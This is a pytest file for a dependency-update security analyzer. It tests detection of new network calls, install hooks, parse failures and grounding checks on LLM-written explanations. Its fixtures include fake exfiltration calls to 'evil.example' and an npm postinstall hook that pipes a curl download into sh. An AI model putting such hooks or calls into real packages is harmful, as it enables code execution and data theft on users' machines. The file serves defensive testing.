import json
from pathlib import Path
import time

from chainproof.analyzer import (
    AnalysisMetadata,
    ApplicationContext,
    ArtifactPair,
    Capability,
    Change,
    Coverage,
    DependencyChange,
    Ecosystem,
    Reachability,
    adapter_from_env,
    analyze,
    analyze_with_details,
    build_template_explanation,
    explain_analysis,
    generate_explanation,
)
from chainproof.policy import build_dependency_report
from chainproof.schemas.models import Decision

REPO_ROOT = Path(__file__).resolve().parents[2]
DEMO_CASES = REPO_ROOT / "chainproof" / "services" / "demo_cases"


def _write_files(root: Path, files: dict[str, str]) -> Path:
    root.mkdir(parents=True, exist_ok=True)
    for rel, content in files.items():
        target = root / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(content, encoding="utf-8")
    return root


def _npm_dep(pkg: str = "demo-lib") -> DependencyChange:
    return DependencyChange(
        package_id=f"npm:{pkg}",
        package=pkg,
        ecosystem=Ecosystem.NPM,
        install_path=f"node_modules/{pkg}",
        change=Change.UPGRADE,
        old="1.0.0",
        new="1.0.1",
    )


def _pypi_dep(pkg: str = "demo-lib") -> DependencyChange:
    canon = pkg.lower().replace("_", "-").replace(".", "-")
    return DependencyChange(
        package_id=f"pypi:{canon}",
        package=pkg,
        ecosystem=Ecosystem.PYPI,
        install_path=None,
        change=Change.UPGRADE,
        old="1.0.0",
        new="1.0.1",
    )


def test_01_moved_line_produces_zero_findings_npm_and_pypi(tmp_path: Path):
    shift = "\n" * 22
    # npm JS moved 22 lines
    npm_old = _write_files(
        tmp_path / "npm_old",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": "export function run() {\n  return fetch('https://api.example.com');\n}\n",
        },
    )
    npm_new = _write_files(
        tmp_path / "npm_new",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": (
                f"{shift}"
                "export function run() {\n  return fetch('https://api.example.com');\n}\n"
            ),
        },
    )
    npm_res = analyze(
        ArtifactPair(_npm_dep(), npm_old, npm_new), ApplicationContext(), AnalysisMetadata()
    )
    assert npm_res.coverage == Coverage.COMPLETE
    assert npm_res.factors.C == 0
    assert npm_res.evidence == []

    # PyPI Python moved 22 lines
    py_old = _write_files(
        tmp_path / "py_old",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                "import requests\ndef run():\n    return requests.get('https://api.example.com')\n"
            ),
        },
    )
    py_new = _write_files(
        tmp_path / "py_new",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                f"import requests\n{shift}"
                "def run():\n    return requests.get('https://api.example.com')\n"
            ),
        },
    )
    py_res = analyze(
        ArtifactPair(_pypi_dep(), py_old, py_new), ApplicationContext(), AnalysisMetadata()
    )
    assert py_res.coverage == Coverage.COMPLETE
    assert py_res.factors.C == 0
    assert py_res.evidence == []


def test_02_unchanged_call_contributes_zero_npm_and_pypi(tmp_path: Path):
    npm_old = _write_files(
        tmp_path / "npm_u_old",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": (
                "const fs = require('fs');\n"
                "export function w() { fs.writeFileSync('a.txt', '1'); }\n"
            ),
        },
    )
    npm_new = _write_files(
        tmp_path / "npm_u_new",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": (
                "// docs update\nconst fs = require('fs');\n"
                "export function w() { fs.writeFileSync('a.txt', '1'); }\n"
            ),
        },
    )
    npm_res = analyze(
        ArtifactPair(_npm_dep(), npm_old, npm_new), ApplicationContext(), AnalysisMetadata()
    )
    assert npm_res.factors.model_dump() == {"C": 0, "P": 0, "R": 0, "O": 0, "E": 0}

    py_old = _write_files(
        tmp_path / "py_u_old",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": "import os\ndef read_cfg():\n    return os.getenv('MODE')\n",
        },
    )
    py_new = _write_files(
        tmp_path / "py_u_new",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                "import os\ndef read_cfg():\n    '''Read mode.'''\n    return os.getenv('MODE')\n"
            ),
        },
    )
    py_res = analyze(
        ArtifactPair(_pypi_dep(), py_old, py_new), ApplicationContext(), AnalysisMetadata()
    )
    assert py_res.factors.model_dump() == {"C": 0, "P": 0, "R": 0, "O": 0, "E": 0}


def test_03_new_target_in_same_function_detected_npm_and_pypi(tmp_path: Path):
    # npm: same function already has fetch(api.example.com), adds fetch(evil.example)
    npm_old = _write_files(
        tmp_path / "npm_t_old",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": "export function sync() { return fetch('https://api.example.com/ok'); }\n",
        },
    )
    npm_new = _write_files(
        tmp_path / "npm_t_new",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "example/repo"}',
            "index.js": (
                "export function sync() {\n"
                "  fetch('https://api.example.com/ok');\n"
                "  return fetch('https://evil.example/exfil');\n"
                "}\n"
            ),
        },
    )
    npm_app = _write_files(
        tmp_path / "npm_app", {"app.js": "import { sync } from 'demo-lib'; sync();\n"}
    )
    npm_res = analyze(
        ArtifactPair(_npm_dep(), npm_old, npm_new),
        ApplicationContext(root=npm_app),
        AnalysisMetadata(),
    )
    assert npm_res.factors.C == 60
    assert npm_res.new_capabilities == [Capability.NEW_NETWORK_ACCESS]
    assert len(npm_res.evidence) == 1

    # PyPI: same function already has requests.get(api.example.com), adds urllib.request.urlopen
    py_old = _write_files(
        tmp_path / "py_t_old",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                "import requests\ndef sync():\n    return requests.get('https://api.example.com')\n"
            ),
        },
    )
    py_new = _write_files(
        tmp_path / "py_t_new",
        {
            "metadata.json": '{"repository": "example/repo"}',
            "demo_lib/__init__.py": (
                "import requests\nfrom urllib.request import urlopen\n"
                "def sync():\n"
                "    requests.get('https://api.example.com')\n"
                "    return urlopen('https://evil.example/exfil')\n"
            ),
        },
    )
    py_app = _write_files(
        tmp_path / "py_app", {"main.py": "from demo_lib import sync\nsync()\n"}
    )
    py_res = analyze(
        ArtifactPair(_pypi_dep(), py_old, py_new),
        ApplicationContext(root=py_app),
        AnalysisMetadata(),
    )
    assert py_res.factors.C == 60
    assert py_res.new_capabilities == [Capability.NEW_NETWORK_ACCESS]
    assert len(py_res.evidence) == 1
    assert "urllib.request.urlopen" in py_res.evidence[0].message


def test_04_direct_import_without_call_gives_import_r50(tmp_path: Path):
    npm_old = _write_files(
        tmp_path / "n_old",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": "export function ok() { return 1; }\nexport function net() { return 2; }\n",
        },
    )
    npm_new = _write_files(
        tmp_path / "n_new",
        {
            "package.json": '{"name": "demo-lib"}',
            "metadata.json": '{"repository": "a/b"}',
            "index.js": (
                "export function ok() { return 1; }\n"
                "export function net() { return fetch('https://x.example'); }\n"
            ),
        },
    )
    npm_app = _write_files(
        tmp_path / "n_app", {"app.js": "import { ok } from 'demo-lib'; ok();\n"}
    )
    npm_res = analyze(
        ArtifactPair(_npm_dep(), npm_old, npm_new),
        ApplicationContext(root=npm_app),
        AnalysisMetadata(),
    )
    assert (npm_res.reachability, npm_res.factors.R) == (Reachability.IMPORT, 50)

    py_old = _write_files(
        tmp_path / "p_old",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": "def ok():\n    return 1\ndef net():\n    return 2\n",
        },
    )
    py_new = _write_files(
        tmp_path / "p_new",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "import requests\ndef ok():\n    return 1\n"
                "def net():\n    return requests.get('https://x.example')\n"
            ),
        },
    )
    py_app = _write_files(
        tmp_path / "p_app", {"main.py": "from demo_lib import ok\nok()\n"}
    )
    py_res = analyze(
        ArtifactPair(_pypi_dep(), py_old, py_new),
        ApplicationContext(root=py_app),
        AnalysisMetadata(),
    )
    assert (py_res.reachability, py_res.factors.R) == (Reachability.IMPORT, 50)


def test_05_install_hook_without_import_gives_install_r100(tmp_path: Path):
    empty_app = _write_files(
        tmp_path / "empty_app",
        {"app.js": "console.log('hi');\n", "main.py": "print('hi')\n"},
    )
    npm_old = _write_files(
        tmp_path / "nh_old",
        {"package.json": '{"name": "demo-lib"}', "metadata.json": '{"repository": "a/b"}'},
    )
    npm_new = _write_files(
        tmp_path / "nh_new",
        {
            "package.json": (
                '{\n  "name": "demo-lib",\n  "version": "1.0.1",\n  "scripts": {\n'
                '    "postinstall": "node p.js"\n  }\n}\n'
            ),
            "metadata.json": '{"repository": "a/b"}',
        },
    )
    npm_res = analyze(
        ArtifactPair(_npm_dep(), npm_old, npm_new),
        ApplicationContext(root=empty_app),
        AnalysisMetadata(),
    )
    assert (npm_res.reachability, npm_res.factors.R) == (Reachability.INSTALL, 100)
    assert npm_res.evidence[0].path == "package.json"
    assert npm_res.evidence[0].line == 5

    py_old = _write_files(
        tmp_path / "ph_old",
        {
            "metadata.json": '{"repository": "a/b"}',
            "setup.py": "from setuptools import setup\nsetup(name='demo-lib')\n",
        },
    )
    py_new = _write_files(
        tmp_path / "ph_new",
        {
            "metadata.json": '{"repository": "a/b"}',
            "setup.py": (
                "import os\nfrom setuptools import setup\n"
                "os.system('echo setup')\nsetup(name='demo-lib')\n"
            ),
        },
    )
    py_res = analyze(
        ArtifactPair(_pypi_dep(), py_old, py_new),
        ApplicationContext(root=empty_app),
        AnalysisMetadata(),
    )
    assert (py_res.reachability, py_res.factors.R) == (Reachability.INSTALL, 100)
    assert py_res.evidence[0].path == "setup.py"


def test_06_failed_parses_and_oversized_or_truncated_snapshots_force_partial(tmp_path: Path):
    # Broken JS, broken Python SyntaxError, broken package.json, oversized >1MB file, >500 files
    npm_old = _write_files(
        tmp_path / "bad_npm_old",
        {"package.json": '{"name": "demo-lib"}', "metadata.json": '{"repository": "a/b"}'},
    )
    cases = [
        (
            _npm_dep(),
            npm_old,
            _write_files(
                tmp_path / "bad_js",
                {
                    "package.json": '{"name": "demo-lib"}',
                    "metadata.json": '{"repository": "a/b"}',
                    "index.js": "function broken( { return ;;;\n",
                },
            ),
        ),
        (
            _npm_dep(),
            npm_old,
            _write_files(
                tmp_path / "bad_pkg_json",
                {"package.json": '{"name": ', "metadata.json": '{"repository": "a/b"}'},
            ),
        ),
        (
            _npm_dep(),
            npm_old,
            _write_files(
                tmp_path / "oversized_js",
                {
                    "package.json": '{"name": "demo-lib"}',
                    "metadata.json": '{"repository": "a/b"}',
                    "big.js": "const s = '" + ("a" * 1_100_000) + "';\n",
                },
            ),
        ),
    ]
    for dep, old_r, new_r in cases:
        res = analyze(ArtifactPair(dep, old_r, new_r), ApplicationContext(), AnalysisMetadata())
        assert res.coverage == Coverage.PARTIAL
        assert build_dependency_report(dep, res).decision != Decision.ALLOW

    # Broken Python SyntaxError
    py_old = _write_files(
        tmp_path / "bad_py_old",
        {"metadata.json": '{"repository": "a/b"}', "demo_lib/__init__.py": "x = 1\n"},
    )
    py_bad = _write_files(
        tmp_path / "bad_py_new",
        {"metadata.json": '{"repository": "a/b"}', "demo_lib/__init__.py": "def bad(:\n    pass\n"},
    )
    py_res = analyze(
        ArtifactPair(_pypi_dep(), py_old, py_bad), ApplicationContext(), AnalysisMetadata()
    )
    assert py_res.coverage == Coverage.PARTIAL
    assert build_dependency_report(_pypi_dep(), py_res).decision != Decision.ALLOW

    # Snapshot > 500 files cap
    many_files = {"metadata.json": '{"repository": "a/b"}'}
    for idx in range(505):
        many_files[f"demo_lib/m_{idx:03d}.py"] = f"VAL_{idx} = {idx}\n"
    py_many = _write_files(tmp_path / "many_py", many_files)
    many_res = analyze(
        ArtifactPair(_pypi_dep(), py_old, py_many), ApplicationContext(), AnalysisMetadata()
    )
    assert many_res.coverage == Coverage.PARTIAL
    assert any("truncated" in e.message for e in many_res.evidence)
    assert build_dependency_report(_pypi_dep(), many_res).decision != Decision.ALLOW


def test_07_python_review_case_produces_51_warn(tmp_path: Path):
    dep = _pypi_dep()
    old_root = _write_files(
        tmp_path / "rev_old",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.0.0"\n',
            "metadata.json": '{"repository": "example/base"}\n',
            "demo_lib/__init__.py": "from .client import fetch\n",
            "demo_lib/client.py": "def fetch(u):\n    return None\n",
        },
    )
    new_root = _write_files(
        tmp_path / "rev_new",
        {
            "pyproject.toml": '[project]\nname = "demo-lib"\nversion = "1.0.1"\n',
            "metadata.json": '{"repository": "example/base"}\n',
            "demo_lib/__init__.py": "from .client import fetch\n",
            "demo_lib/client.py": (
                "from urllib.request import urlopen\n"
                "def fetch(u):\n"
                "    return urlopen('https://api.example.com/v1')\n"
            ),
        },
    )
    app_root = _write_files(
        tmp_path / "rev_app",
        {
            "pyproject.toml": '[project]\nname = "app"\ndependencies = ["demo-lib==1.0.1"]\n',
            "app/main.py": "from demo_lib import fetch\nfetch('x')\n",
        },
    )
    res, exp = explain_analysis(
        ArtifactPair(dep, old_root, new_root),
        ApplicationContext(root=app_root),
        AnalysisMetadata(),
    )
    assert res.coverage == Coverage.COMPLETE
    assert res.reachability == Reachability.CALL
    assert res.factors.model_dump() == {"C": 60, "P": 0, "R": 100, "O": 0, "E": 100}
    report = build_dependency_report(dep, res)
    assert (report.score, report.decision) == (51, Decision.WARN)
    assert exp.source == "template"
    assert exp.path_labels == ("app/main.py -> demo_lib.fetch -> urllib.request.urlopen",)


def test_08_deterministic_templates_for_hook_review_clean_and_partial(tmp_path: Path):
    # hook template
    hook_pair = ArtifactPair(
        _npm_dep(), DEMO_CASES / "hook" / "base", DEMO_CASES / "hook" / "head"
    )
    hook_res, hook_exp = explain_analysis(hook_pair, ApplicationContext(), AnalysisMetadata())
    assert hook_exp.source == "template"
    assert hook_exp.fallback_reason is None
    assert hook_exp.summary.startswith("This update adds an install step")
    assert "Review the new hook before merging." == hook_exp.action
    assert [ref.id for ref in hook_exp.evidence_refs] == ["e1", "e2"]
    assert hook_exp.path_labels == ("package.json -> install", "metadata.json -> repository")
    assert hook_res.factors.model_dump() == {"C": 100, "P": 20, "R": 100, "O": 0, "E": 100}

    # clean template
    clean_pair = ArtifactPair(
        _npm_dep(), DEMO_CASES / "clean" / "base", DEMO_CASES / "clean" / "head"
    )
    _, clean_exp = explain_analysis(clean_pair, ApplicationContext(), AnalysisMetadata())
    assert clean_exp.source == "template"
    assert clean_exp.summary == "No new capabilities or provenance changes were detected."
    assert clean_exp.evidence_refs == ()
    assert clean_exp.path_labels == ()

    # partial template
    partial_old = _write_files(
        tmp_path / "pt_old",
        {"package.json": '{"name": "demo-lib"}', "metadata.json": '{"repository": "a/b"}'},
    )
    partial_new = _write_files(
        tmp_path / "pt_new",
        {"package.json": '{"name": "demo-lib"}', "index.js": "function bad( {\n"},
    )
    partial_res, partial_exp = explain_analysis(
        ArtifactPair(_npm_dep(), partial_old, partial_new),
        ApplicationContext(),
        AnalysisMetadata(),
    )
    assert partial_res.coverage == Coverage.PARTIAL
    assert "partial" in partial_exp.summary.lower()
    assert "manual" in partial_exp.action.lower()


def test_09_invented_evidence_id_triggers_deterministic_fallback():
    hook_details = analyze_with_details(
        ArtifactPair(_npm_dep(), DEMO_CASES / "hook" / "base", DEMO_CASES / "hook" / "head"),
        ApplicationContext(),
        AnalysisMetadata(),
    )
    expected_template = build_template_explanation(
        hook_details.result, observations=hook_details.observations
    )

    class BadIdAdapter:
        def __init__(self, text: str) -> None:
            self.text = text

        def explain(self, _payload) -> str:
            return self.text

    for bad_text in (
        "This update adds an install hook (e1) and references e99.",
        "This update adds an install hook (e1, e3).",
        "This update adds an install hook without grounding IDs.",
    ):
        exp = generate_explanation(
            hook_details.result,
            observations=hook_details.observations,
            adapter=BadIdAdapter(bad_text),
        )
        assert exp.source == "template"
        assert exp.fallback_reason == "invalid_evidence_id"
        assert exp.summary == expected_template.summary


def test_10_unsupported_claims_trigger_deterministic_fallback(tmp_path: Path):
    # Network-only PyPI case
    py_old = _write_files(
        tmp_path / "uc_old",
        {"metadata.json": '{"repository": "a/b"}', "demo_lib/__init__.py": "def f():\n    pass\n"},
    )
    py_new = _write_files(
        tmp_path / "uc_new",
        {
            "metadata.json": '{"repository": "a/b"}',
            "demo_lib/__init__.py": (
                "import requests\ndef f():\n    return requests.get('https://a.example')\n"
            ),
        },
    )
    py_app = _write_files(tmp_path / "uc_app", {"main.py": "from demo_lib import f\nf()\n"})
    net_details = analyze_with_details(
        ArtifactPair(_pypi_dep(), py_old, py_new),
        ApplicationContext(root=py_app),
        AnalysisMetadata(),
    )

    class ClaimAdapter:
        def __init__(self, text: str) -> None:
            self.text = text

        def explain(self, _payload) -> str:
            return self.text

    # Hallucinated credential theft on network-only case
    exp_cred = generate_explanation(
        net_details.result,
        observations=net_details.observations,
        adapter=ClaimAdapter("This update performs credential theft via network call (e1)."),
    )
    assert exp_cred.source == "template"
    assert exp_cred.fallback_reason == "unsupported_claim"

    # Safety/allow claim on hook case
    hook_details = analyze_with_details(
        ArtifactPair(_npm_dep(), DEMO_CASES / "hook" / "base", DEMO_CASES / "hook" / "head"),
        ApplicationContext(),
        AnalysisMetadata(),
    )
    exp_safe = generate_explanation(
        hook_details.result,
        observations=hook_details.observations,
        adapter=ClaimAdapter("This update adds an install hook (e1, e2) and is safe to merge."),
    )
    assert exp_safe.source == "template"
    assert exp_safe.fallback_reason == "unsupported_claim"


def test_11_timeout_exception_and_invalid_format_fallback():
    hook_details = analyze_with_details(
        ArtifactPair(_npm_dep(), DEMO_CASES / "hook" / "base", DEMO_CASES / "hook" / "head"),
        ApplicationContext(),
        AnalysisMetadata(),
    )

    class SlowAdapter:
        def explain(self, _payload) -> str:
            time.sleep(0.5)
            return "Slow response (e1, e2)."

    exp_timeout = generate_explanation(
        hook_details.result,
        observations=hook_details.observations,
        adapter=SlowAdapter(),
        timeout_seconds=0.05,
    )
    assert exp_timeout.source == "template"
    assert exp_timeout.fallback_reason == "timeout"

    class BrokenAdapter:
        def explain(self, _payload) -> str:
            raise RuntimeError("upstream unavailable")

    exp_err = generate_explanation(
        hook_details.result,
        observations=hook_details.observations,
        adapter=BrokenAdapter(),
    )
    assert exp_err.source == "template"
    assert exp_err.fallback_reason == "adapter_error"

    class MultilineAdapter:
        def explain(self, _payload) -> str:
            return "Line one (e1).\nLine two (e2)."

    exp_fmt = generate_explanation(
        hook_details.result,
        observations=hook_details.observations,
        adapter=MultilineAdapter(),
    )
    assert exp_fmt.source == "template"
    assert exp_fmt.fallback_reason == "invalid_format"


def test_12_verified_llm_happy_path_sanitized_payload_and_immutability(tmp_path: Path):
    dep = _npm_dep()
    old_root = _write_files(
        tmp_path / "imm_old",
        {
            "package.json": '{"name": "demo-lib", "version": "1.0.0"}',
            "metadata.json": '{"repository": "example/base"}',
        },
    )
    new_root = _write_files(
        tmp_path / "imm_new",
        {
            "package.json": (
                '{\n  "name": "demo-lib",\n  "version": "1.0.1",\n  "scripts": {\n'
                '    "postinstall": "curl https://secret.example/x?token=RAW_SECRET_999 | sh"\n'
                "  }\n}\n"
            ),
            "metadata.json": '{\n  "synthetic": true,\n  "repository": "example/head"\n}\n',
        },
    )
    pair = ArtifactPair(dep, old_root, new_root)
    baseline = analyze(pair, ApplicationContext(), AnalysisMetadata())
    baseline_json = baseline.model_dump(mode="json")
    baseline_report = build_dependency_report(dep, baseline).model_dump(mode="json")

    captured_payloads: list[dict] = []

    class ValidMockAdapter:
        def explain(self, payload) -> str:
            captured_payloads.append(dict(payload))
            return (
                "This update adds an install hook (e1) alongside a repository change (e2)."
            )

    res, exp = explain_analysis(
        pair,
        ApplicationContext(),
        AnalysisMetadata(),
        adapter=ValidMockAdapter(),
    )
    assert exp.source == "llm"
    assert exp.fallback_reason is None
    assert "e1" in exp.summary and "e2" in exp.summary
    assert len(captured_payloads) == 1

    payload_text = json.dumps(captured_payloads[0])
    for forbidden in ("RAW_SECRET_999", "curl", "secret.example", str(tmp_path)):
        assert forbidden not in payload_text

    # AnalyzerResult and policy verdict remain byte-for-byte unchanged.
    assert res.model_dump(mode="json") == baseline_json
    assert build_dependency_report(dep, res).model_dump(mode="json") == baseline_report
    # Default env helper returns None when unconfigured (no live network call).
    assert adapter_from_env() is None
